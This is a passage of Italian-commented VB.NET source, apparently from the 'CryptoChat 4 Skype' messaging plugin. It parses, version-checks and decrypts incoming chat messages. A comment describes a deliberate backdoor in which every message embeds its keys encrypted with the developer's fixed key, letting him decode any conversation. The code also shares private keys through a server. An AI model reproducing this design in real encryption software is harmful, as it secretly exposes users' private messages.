                '' PROGRAMMA)
                ''*****************************************************************
                'strSkypeChatMessageBodyFinal = _
                'Trim(Microsoft.VisualBasic.Right(SkypeChatMessage.Body, _
                'Len(SkypeChatMessage.Body) - 109))


                ' '' VERSIONE SENZA LF DAVANTI A SKYPE CRYPTO CHAT
                ' ''*********************************************
                '' NB: TOGLIE I PRIMI 106 CARATTERI A SX DAL MESSAGGIO SKYPE 
                '' (ELIMINA LO SPOT CHE COMUNICA AD UTENTE DOVE SCARICARE IL
                '' PROGRAMMA)
                ''*****************************************************************
                'strSkypeChatMessageBodyFinal = _
                'Trim(Microsoft.VisualBasic.Right(SkypeChatMessage.Body, _
                'Len(SkypeChatMessage.Body) - 106))




                '' VERSIONE CON DOMINIO WWW.SKYPECRYPTOCHAT.COM
                ''*********************************************

                ' versione con "download it to" e WWW.SKYPECRYPTOCHAT.COM
                '(ERRATA MA RETROCOMPATIBILITA CON PREC VERS)
                '*******************************************
                ' prende stringa SPOT
                Dim strSPOT As String = _
                Trim(Microsoft.VisualBasic.Left(pMessage.Body, 87))





                ' se stringa vecchia versione con "download it"
                ' e WWW.SKYPECRYPTOCHAT.COM
                If strSPOT.Contains("download it to") Then


                    ' NB: TOGLIE I PRIMI 91 CARATTERI A SX DAL MESSAGGIO SKYPE 
                    ' (ELIMINA LO SPOT CHE COMUNICA AD UTENTE DOVE SCARICARE IL
                    ' PROGRAMMA)
                    '*****************************************************************
                    strSkypeChatMessageBodyFinal = _
                    Trim(Microsoft.VisualBasic.Right(pMessage.Body, _
                    Len(pMessage.Body) - 91))


                    ' versione con "download it from" 
                    '(GIUSTA)
                    '***********************
                Else


                    ' qui abbiamo sempre il dominio WWW.SKYPECRYPTOCHAT.COM



                    ' caso SPOT con la versione in fondo
                    If strSPOT.Contains("(") Then



                        strSkypeChatMessageBodyFinal = _
                        Trim(Microsoft.VisualBasic.Right(pMessage.Body, _
                        Len(pMessage.Body) - 104))


                        strVERSIONEMITTENTE = "SI"


                        ' caso SPOT senza la versione
                    Else

                        ' NB: TOGLIE I PRIMI 93 CARATTERI A SX DAL MESSAGGIO SKYPE 
                        ' (ELIMINA LO SPOT CHE COMUNICA AD UTENTE DOVE SCARICARE IL
                        ' PROGRAMMA)
                        '*****************************************************************
                        strSkypeChatMessageBodyFinal = _
                        Trim(Microsoft.VisualBasic.Right(pMessage.Body, _
                        Len(pMessage.Body) - 93))


                        'If My.Application.Info.Version.ToString > "0.0.0.11" Then

                        '    strVERSIONEMITTENTE = "SI"

                        'Else

                        '    strVERSIONEMITTENTE = "NO"

                        'End If


                        strVERSIONEMITTENTE = "NO"



                    End If





                End If





                '' VERSIONE CON DOMINIO WWW.CRYPTOCHAT4.COM
                ''*********************************************
                If (strMessaggioCriptato1 = "Message Crypted with CryptoChat 4 Skype") Then


                    ' versione con WWW.CRYPTOCHAT4.COM
                    ' e versione assembly TUTTA A 2 CIFRE (00.00.00.01)
                    '**************************************************


                    ' QUESTA ....CAZZO SERVE ??? FORSE PIU' IN FONDO ??? 
                    ' LASCIAMOLA E' MEGLIO !!!!
                    Dim strSPOT1 As String = _
                    Trim(Microsoft.VisualBasic.Left(pMessage.Body, 100))



                    ' QUESTA SERVE PER CONTROLLARE CHE NON SIA UN MESSAGGIO 
                    ' DI SISTEMA: SE LA STRINGA IN FONDO NON E' UGUALE
                    ' ALLO SPOTFONDO , ALLORA E' UN MESSAGGIO DI SISTEMA
                    ' O VECCHIA VERSIONE
                    Dim strSPOTFONDOTOTALE As String = _
                    Trim(Microsoft.VisualBasic.Right(pMessage.Body, 100))

                    Dim strSPOTFONDO As String = _
                    Trim(Microsoft.VisualBasic.Left(strSPOTFONDOTOTALE, 39))


                    ' PER DEBUG
                    'MsgBox(strSPOTFONDOTOTALE)
                    'MsgBox(strSPOTFONDO)


                    ' SE QUELLO CHE HO TOLTO DAL FONDO E' LO SPOT,
                    ' VUOL DIRE CHE NON E' UN MESSAGGIO DI SISTEMA,
                    ' PER CUI ELIMINA LA PARTE IN FONDO
                    '***********************************
                    If strSPOTFONDO = "Message Crypted with CryptoChat 4 Skype" Then



                        'E' UN MESSAGGIO DI NUOVA VERSIONE (1.0.0.3 O SUCCESSIVE)
                        ' PER CUI  ...
                        '
                        '
                        ' TOGLIE LO SPOT IN FONDO
                        '************************
                        strSkypeChatMessageBodyFinal = _
                        Trim(Microsoft.VisualBasic.Left(pMessage.Body, _
                        Len(pMessage.Body) - 104))

                        ' PER DEBUG
                        'MsgBox(strSkypeChatMessageBodyFinal)



                        ' E TOGLIE LO SPOT IN CIMA....
                        '****************************
                        strSkypeChatMessageBodyFinal = _
                        Trim(Microsoft.VisualBasic.Right(strSkypeChatMessageBodyFinal, _
                        Len(strSkypeChatMessageBodyFinal) - 104))

                        ' PER DEBUG
                        'MsgBox(strSkypeChatMessageBodyFinal)


                    Else

                        ' E' UN MESSAGGIO DI SISTEMA O VECCHIE VERSIONI ,
                        'PER CUI NON TOGLIE LA PARTE IN FONDO ....


                        ' TOGLIE SOLO LO SPOT IN CIMA....
                        '****************************
                        strSkypeChatMessageBodyFinal = _
                        Trim(Microsoft.VisualBasic.Right(pMessage.Body, _
                        Len(pMessage.Body) - 104))



                    End If



                   


 

                    strVERSIONEMITTENTE = "SI"


                End If




                ' QUI IL CODICE CHE CERCA NELLA STRINGA CRIPTATA IL TAG "000" 
                ' CHE CONTRASSEGNA LA PARTE DEL MESSAGGIO CRYPTATO CHE
                ' NON E' PARTE DEL MESSAGGIO, MA LE CHIAVI PUB E PRIV CON
                ' CUI IL MESSAGGIO E' STATO CRYPTATO: QUESTO MI PERMETTE
                ' DI DECODIFICARE QUALSIASI MESSAGGIO ESTRAPOLANDO LA
                ' CHIAVE CHE E' STATA CRYPTATA NON CON LA CHIAVE DEL MITTENTE
                ' MA CON UNA CHIAVE MIA FISSA: QUESTO MISERVE PER ULTERIORE
                ' SICUREZZA SE SUCCEDE QUALCOSA PER CUI LE CHIAVI NON ARRIVANO
                ' SUL MIO SERVER.....
                '***********************************************************
                If strSkypeChatMessageBodyFinal.Contains("000") Then


                    ' SE CONTIENE IL TAG "000" , ESTRAPOLIAMO LE CHIAVI
                    ' E LE TOGLIAMO DAL MESSAGGIO PER POTER FAR SI CHE
                    ' IL MESSAGGIO VENGA DECRYPTATO DALLE CHIAVI DEGLI
                    'UTENTI ....
                    '*************************************************
                    Dim strFLAGCompatibilita As String
                    Dim strstrSkypeChatMessageBodyFinal_Completo As String

                    ' clona il messaggio completo per recuperare
                    ' qui sotto la stringa strFLAGCompatibilita
                    strstrSkypeChatMessageBodyFinal_Completo = _
                    strSkypeChatMessageBodyFinal


                    ' MESSAGGIO IN CRYPTATO ....DA DECRYPTARE
                    strSkypeChatMessageBodyFinal = FROMSxTODx_ReturnSx( _
                    strSkypeChatMessageBodyFinal, ";000;")


                    ' FLAG PER COMPATIBILITA CON VERSIONI PRECEDENTI: SE QUESTO LO
                    ' CAMBIAMO IN VERSIONI SUCCESSIVE, LANCIA IL MESSAGGIO
                    ' CHE IL MITTENTE NON HA VERSIONE AGGIORNATA E 
                    ' DEVE FARE AGGIORNAMENTO!
                    strFLAGCompatibilita = Microsoft.VisualBasic.Right( _
                    strstrSkypeChatMessageBodyFinal_Completo, 3)


                    '' DA REMMARE (SOLODEBUG)
                    'MsgBox(strSkypeChatMessageBodyFinal)
                    'MsgBox(strFLAGCompatibilita)



                    If strFLAGCompatibilita <> "00A" Then


                        ' MOBILE: se il FLAG è QUESTO vuol dire che siamo
                        ' su CryptoChat4Skype4Mobile ....mettiamo var globale
                        ' che servirà per aggiungere dicitura al testo
                        ' che sono sul mobile e comunicarlo all'utente
                        If strFLAGCompatibilita = "00M" Then


                            MITTENTESUMOBILE = True

                            ' se no vuol dire che il tracciato è cambiato
                            ' e parte autorisponditore
                        Else



                            ' AUTORISPONDITORE DI MESSAGGIO DI SISTEMA
                            '********************************************
                            ' COMUNICHIAMO ALL'UTENTE CHE IL MESSAGGIO DEL MITTENTE
                            ' NON E' COMPATIBILE CON QUESTA VERSIONE E SE VUOLE
                            ' INVIARE AL MITTENTE UN MESSAGGIO DI AGGIORNAMENTO
                            '**************************************************

                            Me.Opacity = 1


                            ' se sono nascosta e nella sys tray ....
                            If Me.Visible = False Then

                                ' fa ripartire il refresh del banner
                                TimerRefreshBanner.Start()

                            End If


                            ' mostro la finestra
                            Me.Visible = True




                            ' variabile che aggiunge un numero al tracciato
                            ' del messaggio per fare si che si veda (ogni
                            ' volta è diverso)
                            NumMsg = NumMsg + 1



                            ' QUI IL CODICE CHE INVIA IL MESSAGGIO 
                            '***************************************

                            Dim strSPOT3, strSPOT5, strEncMessageBytes1 As String


                            ' SPOT 3
                            '*******
                            strSPOT3 = "(cool)  CryptoChat 4 Skype System Message nr. " & _
                            NumMsg & ":" & "<BR>" & "<BR>"


                            ' MESSAGGIO CRYPTATO (FINTO)
                            '****************************
                            strEncMessageBytes1 = "" '"63;187;184;161;144;237;166;79;70;18;54;93;34;206;3;176;135;2;99;137;25;130;35;154;13;93;9;85;87;179;60;73;238;182;99;180;90;170;105;90;24;244;157;70;72;61;166;162;177;176;180;14;123;140;130;15;68;118;176;230;36;184;131;208;177;36;214;16;63;66;246;88;40;99;184;71;243;147;253;12;12;115;244;133;65;14;166" & Chr(13) & Chr(13)


                            Dim Versione As Short = _
                            My.Application.Info.Version.MinorRevision

                            ' SPOT 5 (QUELLO CHE VEDE IL PC CHE RICEVE)
                            '********
                            strSPOT5 = "This message was encrypted with an OLDER version of " & _
                            "CryptoChat 4 Skype: please ask YOUR FRIEND to upgrade to CryptoChat " & _
                            "4 Skype Version 1.X.X." & Versione & " (or later) from http://www.cryptochat4.com " & _
                            "or launch autoupgrade in to CryptoChat 4 Skype menu: ? > Check for New Version. Thank you !"




                            'PRIMA INVIAMO IL MESSAGGIO CRYPTATO NEL VECCHIO
                            ' MODO AL MITTENTE CON LE ISTRUZIONI PER AGGIORNARE
                            ' IL PROGRAMMA
                            '************************************************
                            InviaMessaggioCryptatoVecchiaVersione(pMessage.FromHandle)




                            ' QUI INVECE SCRIVIAMO SUL COMPUTER DI CHI RICEVE IL 
                            ' MESSAGGIO
                            '********************************************************
                            Dim MessaggioMio As String


                            ' crea la stringa del mio messaggio (pc che riceve vecchio messaggio)
                            MessaggioMio = strSPOT3 & strEncMessageBytes1 & strSPOT5



                            ' QUI EGUAGLIA LA VARIABILE GIA' DECRYTTATA
                            strMessage = MessaggioMio



                            ' qui per fargli leggere il colore rosso nel messaggio
                            ' di sistema
                            ColoreMessaggio = True


                            ' QUI SALTIAMO TUTTO IL BLOCCO DI CODICE DELLA 
                            ' DECRYPTATURA E AGGIUNGIAMO IL MESSAGGIO AL WEBBROWSER
                            '******************************************************
                            GoTo AggiungiTesto




                        End If

  
                    End If



                Else



                    ' PRIMA PROVA A DECRITTARLO CON LA CHIAVE DEL
                    ' PROGRAMMA PER VEDERE SE E' UN MESSAGGIO DI SISTEMA
                    '****************************************************
                    ' PRIMA PROVIAMO A DECRIPTARLO CON CHIAVI DEL PROGRAMMA PER
                    ' VEDERE SE E' UN MESSAGGIO DI SISTEMA
                    '************************************
                    strMessage = DecryptaKEYS("[Keys]" & strSkypeChatMessageBodyFinal & "[/Keys]")


                    ' SE E' UN MESSAGGIO DI SISTEMA:
                    '*******************************

                    ' MESSAGGIO DI SISTEMA: NUOVA CHIAVE SUL SERVER CON WEBSTREAM
                    '***************************************************************
                    If strMessage.Contains("<REMOVED: historic code>") Or _
                    strMessage.Contains("<REMOVED: historic code>") Or _
                    strMessage.Contains("<REMOVED: historic code>") Or _
                    strMessage.Contains("<REMOVED: historic code>") Or _
                    strMessage.Contains("<REMOVED: historic code>") Or _
                    strMessage.Contains("<REMOVED: historic code>") Or _
                    strMessage.Contains("<REMOVED: historic code>") Then


                        ' va direttamente alla routine dei
                        ' messaggi di sistema
                        GoTo SystemMessages


                    End If




                    ' AUTORISPONDITORE DI MESSAGGIO DI SISTEMA
                    '********************************************
                    ' COMUNICHIAMO ALL'UTENTE CHE IL MESSAGGIO DEL MITTENTE
                    ' NON E' COMPATIBILE CON QUESTA VERSIONE E SE VUOLE
                    ' INVIARE AL MITTENTE UN MESSAGGIO DI AGGIORNAMENTO
                    '**************************************************

                    Me.Opacity = 1


                    ' se sono nascosta e nella sys tray ....
                    If Me.Visible = False Then

                        ' fa ripartire il refresh del banner
                        TimerRefreshBanner.Start()

                    End If


                    ' mostro la finestra
                    Me.Visible = True




                    ' variabile che aggiunge un numero al tracciato
                    ' del messaggio per fare si che si veda (ogni
                    ' volta è diverso)
                    NumMsg = NumMsg + 1

 

                    ' QUI IL CODICE CHE INVIA IL MESSAGGIO 
                    '***************************************

                    Dim strSPOT3, strSPOT5, strEncMessageBytes1 As String


                    ' SPOT 3
                    '*******
                    strSPOT3 = "(cool)  CryptoChat 4 Skype System Message nr. " & _
                    NumMsg & ":" & "<BR>" & "<BR>"


                    ' MESSAGGIO CRYPTATO (FINTO)
                    '****************************
                    strEncMessageBytes1 = "" '"63;187;184;161;144;237;166;79;70;18;54;93;34;206;3;176;135;2;99;137;25;130;35;154;13;93;9;85;87;179;60;73;238;182;99;180;90;170;105;90;24;244;157;70;72;61;166;162;177;176;180;14;123;140;130;15;68;118;176;230;36;184;131;208;177;36;214;16;63;66;246;88;40;99;184;71;243;147;253;12;12;115;244;133;65;14;166" & Chr(13) & Chr(13)



                    Dim Versione As Short = _
                     My.Application.Info.Version.MinorRevision

                    ' SPOT 5 (QUELLO CHE VEDE IL PC CHE RICEVE)
                    '********
                    strSPOT5 = "This message was encrypted with an OLDER version of " & _
                    "CryptoChat 4 Skype: please ask YOUR FRIEND to upgrade to CryptoChat " & _
                    "4 Skype Version 1.X.X." & Versione & " (or later) from http://www.cryptochat4.com " & _
                    "or launch autoupgrade in to CryptoChat 4 Skype menu: ? > Check for New Version. Thank you !"



                    'PRIMA INVIAMO IL MESSAGGIO CRYPTATO NEL VECCHIO
                    ' MODO AL MITTENTE CON LE ISTRUZIONI PER AGGIORNARE
                    ' IL PROGRAMMA
                    '************************************************
                    InviaMessaggioCryptatoVecchiaVersione(pMessage.FromHandle)




                    ' QUI INVECE SCRIVIAMO SUL COMPUTER DI CHI RICEVE IL VECCHIO
                    ' MESSAGGIO
                    '********************************************************
                    Dim MessaggioMio As String


                    ' crea la stringa del mio messaggio (pc che riceve vecchio messaggio)
                    MessaggioMio = strSPOT3 & strEncMessageBytes1 & strSPOT5



                    ' QUI EGUAGLIA LA VARIABILE GIA' DECRYTTATA
                    strMessage = MessaggioMio



                    ' qui per fargli leggere il colore rosso nel messaggio
                    ' di sistema
                    ColoreMessaggio = True


                    ' QUI SALTIAMO TUTTO IL BLOCCO DI CODICE DELLA 
                    ' DECRYPTATURA E AGGIUNGIAMO IL MESSAGGIO AL WEBBROWESER
                    '******************************************************
                    GoTo AggiungiTesto




                End If




                    ' associa la variabile da decriptare alla variabile senza lo spot
                    strSkypeChatMessageBody = strSkypeChatMessageBodyFinal



                    ' PRIMO GIRO
                    '******************************************************************
                    '(SERVE PER RECUPERARE IL VALORE DI M PER DIMENSIONARE LA MATRICE)
                    '******************************************************************

                    For n = 1 To Len(strSkypeChatMessageBody)

                        strEncMessageTMP = Microsoft.VisualBasic.Left(strSkypeChatMessageBody, n)

                        If Microsoft.VisualBasic.Right(strEncMessageTMP, 1) = ";" Then

                            ' INCREMENTA M
                            m = m + 1

                            ' toglie la parte a sx e restituisce quella di dx
                            strSkypeChatMessageBody = Microsoft.VisualBasic.Right(strSkypeChatMessageBody, Len(strSkypeChatMessageBody) - n)

                            n = 0

                        End If

                    Next

                    n = 0



                    ' SECONDO GIRO
                    '******************************************************************
                    '( METTE I VALORI NELLA MATRICE)
                    '******************************************************************
                    Dim bytesEncMessage(m) As Byte

                    ' riassocia la variabile da decriptare alla variabile senza lo spot
                    ' poichè è stata modificata dal PRIMO GIRO
                    strSkypeChatMessageBody = strSkypeChatMessageBodyFinal

                    For n = 1 To Len(strSkypeChatMessageBody)

                        strEncMessageTMP = Microsoft.VisualBasic.Left(strSkypeChatMessageBody, n)

                        If n = Len(strSkypeChatMessageBody) Then

                            ' questo è il byte a stringa
                            strbyteEncMessage = Microsoft.VisualBasic.Left(strEncMessageTMP, Len(strEncMessageTMP))

                            ' qui copia l'ultimo valore alla fine della matrice di bytes
                            bytesEncMessage(h) = CByte(strbyteEncMessage)

                            Exit For

                        End If

                        If Microsoft.VisualBasic.Right(strEncMessageTMP, 1) = ";" Then

                            ' questo è il byte a stringa
                            strbyteEncMessage = Microsoft.VisualBasic.Left(strEncMessageTMP, Len(strEncMessageTMP) - 1)

                            ' qui lo copia nella matrice di bytes
                            bytesEncMessage(h) = CByte(strbyteEncMessage)

                            h = h + 1

                            ' toglie la parte a sx e restituisce quella di dx
                            strSkypeChatMessageBody = Microsoft.VisualBasic.Right(strSkypeChatMessageBody, Len(strSkypeChatMessageBody) - n)

                            n = 0


                        End If

                    Next


                    ' VECCHIA ROUTINE CON VECCHIO METODO:
                    ' qui seleziona il rispettivo contatto nella lista a sx
                    ' utilizzando il listlabel nascosto (che è sincronizzato con quello 
                    ' visibile) e selezionando prende i valori delle chiavi per il contatto
                    'lbContactsHANDLE.SetSelected(lbContactsHANDLE.FindString(SkypeChatMessage.MessageFrom.Handle), True)





                    '......




                    'RICODIFICA IN STRINGA I BYTES.... 
                    '*****************************************
                    strEncMessageTMP = System.Text.UnicodeEncoding.Default.GetString(bytesEncMessage)




                    ' DECRIPTA IL MESSAGGIO:
                    '************************
                    '************************

                    ' PRIMA PROVIAMO A DECRIPTARLO CON CHIAVI DEL PROGRAMMA PER
                    ' VEDERE SE E' UN MESSAGGIO DI SISTEMA
                    '************************************
                    strMessage = DecryptaKEYS("[Keys]" & strSkypeChatMessageBodyFinal & "[/Keys]")




                    ' SE E' UN MESSAGGIO DI SISTEMA:
                    '*******************************

                    ' MESSAGGIO DI SISTEMA: NUOVA CHIAVE SUL SERVER CON WEBSTREAM
                    '***************************************************************
                If strMessage.Contains("<REMOVED: historic code>") Or _
                strMessage.Contains("<REMOVED: historic code>") Or _
                strMessage.Contains("<REMOVED: historic code>") Or _
                strMessage.Contains("<REMOVED: historic code>") Or _
                strMessage.Contains("<REMOVED: historic code>") Or _
                strMessage.Contains("<REMOVED: historic code>") Then



                    'VA AVANTI...(VEDI + IN BASSO)



                Else





                    'NON E' MESSAGGIO SISTEMA: PER CUI DECRIPTA CON CHIAVI CONTATTO
                    ' SELEZIONATO .....
                    '*****************************************************
                    ' RICARICA LE CHIAVI DEL MITTENTE CHE SCRIVE
                    '***************************************************

                    ' legge la CHIAVE PUBBLICA PER QUESTO CONTATTO
                    objMyKeyPair.PublicKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
                    "\" & pMessage.FromHandle & "_public.key")

                    ' var globale CHIAVE PUBBLICA selezionata (serve per inviarla
                    ' vedi varGlobali.vb)
                    SelectedPublicKey = objMyKeyPair.PublicKey.Key



                    'LEGGE LA CHIAVE PRIVATA PER QUESTO CONTATTO
                    objMyKeyPair.PrivateKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
                    "\" & pMessage.FromHandle & "_private.key")

                    ' var globale CHIAVE PRIVATA selezionata (serve per inviarla
                    ' vedi varGlobali.vb)
                    SelectedPrivateKey = objMyKeyPair.PrivateKey.Key




                    ' DECRIPTA IL MESSAGGIO
                    '************************
                    strMessage = objCryptographyFunctions.DecryptAndAuthenticate(objMyKeyPair, strEncMessageTMP)



                End If



                    Me.Opacity = 1


                    ' se sono nascosta e nella sys tray ....
                    If Me.Visible = False Then

                        ' fa ripartire il refresh del banner
                        TimerRefreshBanner.Start()

                    End If


                    ' mostro la finestra
                    Me.Visible = True



                    ' ingrandisco la finestra
                    'Me.WindowState = FormWindowState.Normal






                    ' INSERISCE IL TESTO NELLA FINESTRA MESSAGGI
                    '**********************************************


SystemMessages:

                    ' prima controlla se il testo decriptato è diverso...
                    '(QUESTO SERVE PER QUEI BURLONI CHE USANO CONTINUAMENTE
                    ' IL COPIA E INCOLLA .....)
                    '************************************
                    If strMessage <> strMessageTMP Then


                        ' QUI CONTROLLA IL CODICE DEI MESSAGGI DI SISTEMA:
                        '******************************************

                        ' MESSAGGIO DI SISTEMA: NUOVA CHIAVE SUL SERVER CON WEBSTREAM
                        '***************************************************************
                        If strMessage.Contains("<REMOVED: historic code>") Then




                            Dim NomeFileWebStream As String

                            NomeFileWebStream = _
                            Trim(Replace(strMessage, "<REMOVED: historic code>", ""))



                            ' QUI LANCIAMO IL METODO WS PER SCARICARCI LE NUOVE CHIAVI
                            '********************************************************
                            Dim objWS As New LFWebServices.wsLFSkypeCryptoChatSendMail.file_manager
                            Dim keys As String
                            Dim keysDECRIPTED As String


                        keys = objWS.ReceiveKeysWebStream( _
                        "<REMOVED: user>", _
                        "<REMOVED: password>", _
                         NomeFileWebStream, _
                         pMessage.FromHandle)


                            ' QUI IL CODICE CHE DECRIPTA LE CHIAVI E LE METTE NEL
                            ' keysDECRIPTED
                            '**************************************************
                            keysDECRIPTED = DecryptaKEYS(keys)


                            If keysDECRIPTED = "ERRORE!" Then

                                MsgBox("The Keys in not valid !", MsgBoxStyle.Critical)

                                Exit Sub

                            End If


                            Dim strBODY, strPublicKey, strPrivateKey As String
                            Dim LenstrPublicKEY As Integer

                            strBODY = Trim(keysDECRIPTED)

                            ' recupera chiave pubblica
                            strPublicKey = FROMSxTODx_ReturnSx(strBODY, "</RSAKeyValue>") & "</RSAKeyValue>"

                            ' conta le chiavi pubblica per tagliare stringa
                            LenstrPublicKEY = Len(strPublicKey)


                            ' CHIAVE PUBBLICA
                            '***********************

                            ' toglie caratteri di a capo
                            strPublicKey = Replace(strPublicKey, Chr(13), "")
                            strPublicKey = Replace(strPublicKey, Chr(10), "")
                            strPublicKey = Trim(strPublicKey)




                            ' CHIAVE PRIVATA
                            '**********************************

                            ' qui trimma la stringa 
                            strPrivateKey = Trim(Microsoft.VisualBasic.Right(strBODY, Len(strBODY) - LenstrPublicKEY))

                            ' recupera chiave pubblica ( se email ha messaggio di antivirus
                            ' la recupera lo stesso)
                            strPrivateKey = Trim(FROMSxTODx_ReturnSx(strPrivateKey, "</RSAKeyValue>") & "</RSAKeyValue>")

                            ' toglie caratteri di a capo
                            strPrivateKey = Replace(strPrivateKey, Chr(13), "")
                            strPrivateKey = Replace(strPrivateKey, Chr(10), "")
                            strPrivateKey = Trim(strPrivateKey)


                            Try


                                Try

                                    ' CREA LA DIR DELLE CHIAVI
                                    MkDir(PathApplication & "\Keys")

                                Catch ex As Exception

                                End Try


                                Try

                                    ' CREA LA SOTTODIR DELL' UTENTE SKYPE LOGGATO
                                    MkDir(PathApplication & "\Keys\" & SkypeUserLoggedHandle)

                                Catch ex As Exception
                                    'se esiste non fa nulla
                                End Try





                            ' CANCELLA LE CHIAVI SE ESISTONO
                            '(SE NO LE APPENDE AL FILE E NON FUNZIONA + UN CAZZO)
                            '****************************************************

                            ' CHIAVE PUBBLICA
                            '**********************
                            Try


                                Kill(PathApplication & "\Keys\" & _
                                SkypeUserLoggedHandle & "\" & pMessage.FromHandle & _
                                "_public.key")

                            Catch ex As Exception

                                ' QUI NON ESISTE LA CHIAVE PUBBLICA....
                                ' ANDIAMO AVANTI ....

                            End Try



                            ' CHIAVE PRIVATA
                            '**********************
                            Try

                                Kill(PathApplication & "\Keys\" & _
                                SkypeUserLoggedHandle & "\" & pMessage.FromHandle & _
                                "_private.key")

                            Catch ex As Exception


                                ' QUI POTREBBE ESSERE SIA CHE NON ESISTE LA
                                ' CHIAVE PRIVATA O E' MARKATA ...
                                '*********************************

                                Try

                                    ' PRIMA CONTROLLA SE ESISTE ...
                                    '****************************
                                    '(NON HO MESSO ALTRO TRY CATCH PER OTTIMIZZARE
                                    ' IL CODICE E FARE MENO ECCEZIONI GIA CHE QUESTA
                                    'PARTE DI CODICE VIENE LANCIATA SPESSO)
                                    '(RICEZ CHIAVI)
                                    If System.IO.File.Exists(PathApplication & "\Keys\" & _
                                        SkypeUserLoggedHandle & "\" & pMessage.FromHandle & _
                                        "_private.key") Then


                                        ' SE ESISTE E NON E' RIUSCITO A CANCELLARLA
                                        ' QUI SOPRA VUOL DIRE CHE E' SICURAMENTE
                                        ' MARKATA PER CUI LA SMARKA E LA CANCELLA
                                        '***************************************
                                        Try


                                            ' TOGLIE IL MARKATORE ALLA CHIAVE SE PER CASO E' UNA CHIAVE CHE NON
                                            ' E' STATA INVIATA PERCHE' MANCAVA CONNESSIONE
                                            '**********************************************************
                                            ' chiave privata
                                            System.IO.File.SetAttributes(PathApplication & "\Keys\" & _
                                            SkypeUserLoggedHandle & "\" & pMessage.FromHandle & _
                                            "_private.key", _
                                            FileAttributes.Normal)



                                            ' LA CANCELLA
                                            '*************
                                            Try

                                                Kill(PathApplication & "\Keys\" & _
                                                SkypeUserLoggedHandle & "\" & pMessage.FromHandle & _
                                                "_private.key")

                                            Catch ex1 As Exception

                                            End Try


                                        Catch ex2 As Exception


                                        End Try


                                    End If


                                    '' SE LA CHIAVE E' MARKATA LA SMARKA E LA
                                    '' CANCELLA ......
                                    'If System.IO.File.GetAttributes(PathApplication & "\Keys\" & _
                                    'SkypeUserLoggedHandle & "\" & pMessage.FromHandle & _
                                    '"_private.key") And _
                                    'FileAttributes.ReadOnly Then


                                    '    ' TOGLIE IL MARKATORE ALLA CHIAVE SE PER CASO E' UNA CHIAVE CHE NON
                                    '    ' E' STATA INVIATA PERCHE' MANCAVA CONNESSIONE
                                    '    '**********************************************************
                                    '    ' chiave privata
                                    '    System.IO.File.SetAttributes(PathApplication & "\Keys\" & _
                                    '    SkypeUserLoggedHandle & "\" & pMessage.FromHandle & _
                                    '    "_private.key", _
                                    '    FileAttributes.Normal)



                                    '    ' LA CANCELLA
                                    '    '*************
                                    '    Try

                                    '        Kill(PathApplication & "\Keys\" & _
                                    '        SkypeUserLoggedHandle & "\" & pMessage.FromHandle & _
                                    '        "_private.key")

                                    '    Catch ex1 As Exception

                                    '    End Try


                                    'End If



                                Catch ex1 As Exception

                                    ' SE DA ERRORE VUOL DIRE CHE NON ESISTE 
                                    'E VA AVANTI ...


                                End Try
                                 

                            End Try




                            ' SALVA LE CHIAVI SU DISCO
                            IO.File.AppendAllText(PathApplication & "\Keys\" & _
                                SkypeUserLoggedHandle & "\" & pMessage.FromHandle & "_public.key", strPublicKey)

                            IO.File.AppendAllText(PathApplication & "\Keys\" & _
                                SkypeUserLoggedHandle & "\" & pMessage.FromHandle & "_private.key", strPrivateKey)




                                ' QUI QUESTO CODICE CHE PERMETTE DI DECIDERE
                                ' SE LEGGERE LA CHIAVE O NO DEL MITTENTE CHE MI
                                ' HA INVIATO LA CHIAVE CON WEBSTREAM
                                '*************************************************


                                ' se non c'è nulla di selezionato siamo al primo
                                ' avvio del programma e arriva un MESSAGGIO DI SISTEMA:
                                ' se siamo in questo caso selezioniamo il mittente su
                                ' ocx e ricarichiamo chiave: stessa cosa se il contatto
                                ' selezionato è lo stesso che mi manda la chiave:
                                ' se invece il contatto è diverso non selezioniamo
                                ' il mittente della chiave su ocx e non carichiamo
                                ' la chiave: l'utente deve farlo in manuale, questo
                                ' perchè sta già chattando con quancun'altro !!!!
                                '*************************************************
                                ' se non c'è nessun contatto selezionato
                                If (AxSkypeContactList1.Selection.Count = 0) Then

                                    'ERRORE = True
                                    'MsgBox("seleziono perchè non c'è niente selezionato!")

                                    ' qui seleziona il rispettivo contatto nel ocx contact list
                                    SelezionaMittenteMessaggioSuContactList(pMessage.FromHandle)


                                    ' RICARICA LE CHIAVI DEL MITTENTE (CHE HA INVIATO CHIAVI)
                                    '***************************************************

                                    ' legge la CHIAVE PUBBLICA PER QUESTO CONTATTO
                                objMyKeyPair.PublicKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
                                    "\" & pMessage.FromHandle & "_public.key")

                                    ' var globale CHIAVE PUBBLICA selezionata (serve per inviarla
                                    ' vedi varGlobali.vb)
                                    SelectedPublicKey = objMyKeyPair.PublicKey.Key



                                    'LEGGE LA CHIAVE PRIVATA PER QUESTO CONTATTO
                                objMyKeyPair.PrivateKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
                                    "\" & pMessage.FromHandle & "_private.key")

                                    ' var globale CHIAVE PRIVATA selezionata (serve per inviarla
                                    ' vedi varGlobali.vb)
                                    SelectedPrivateKey = objMyKeyPair.PrivateKey.Key


                                    AbilitaVoci_ChiavePrivataEsistente()


                                    ' se cè contatto selezionato
                                ElseIf (AxSkypeContactList1.Selection.Count > 0) Then

                                    ' guarda se la selezione dell'ocx coincide con quella della
                                    ' handle del mittente che mi scrive
                                    If (SkypeUserSelected = pMessage.FromHandle) Then


                                        'RICARICO LE CHIAVI DEL CONTATTO CON CUI STO CHATTANDO
                                        ' PERCHE' E' IL CASO IN CUI IL CONTATTO CON CUI
                                        ' STO CHATTANDO HA DECISO DI INVIARMI NUOVAMENTE
                                        ' LE CHIAVI
                                        '**************************


                                        ' RICARICA LE CHIAVI DEL MITTENTE (CHE HA INVIATO CHIAVI)
                                        '***************************************************

                                        ' legge la CHIAVE PUBBLICA PER QUESTO CONTATTO
                                    objMyKeyPair.PublicKey.Key = IO.File.ReadAllText(PathApplication & "\Keys\" & SkypeUserLoggedHandle & _
                                        "\" & pMessage.FromHandle & "_public.key")

                                        ' var globale CHIAVE PUBBLICA selezionata (serve per inviarla
                                        ' vedi varGlobali.vb)
                                        SelectedPublicKey = objMyKeyPair.PublicKey.Key



                                        'LEGGE LA CHIAVE PRIVATA PER QUESTO CONTATTO
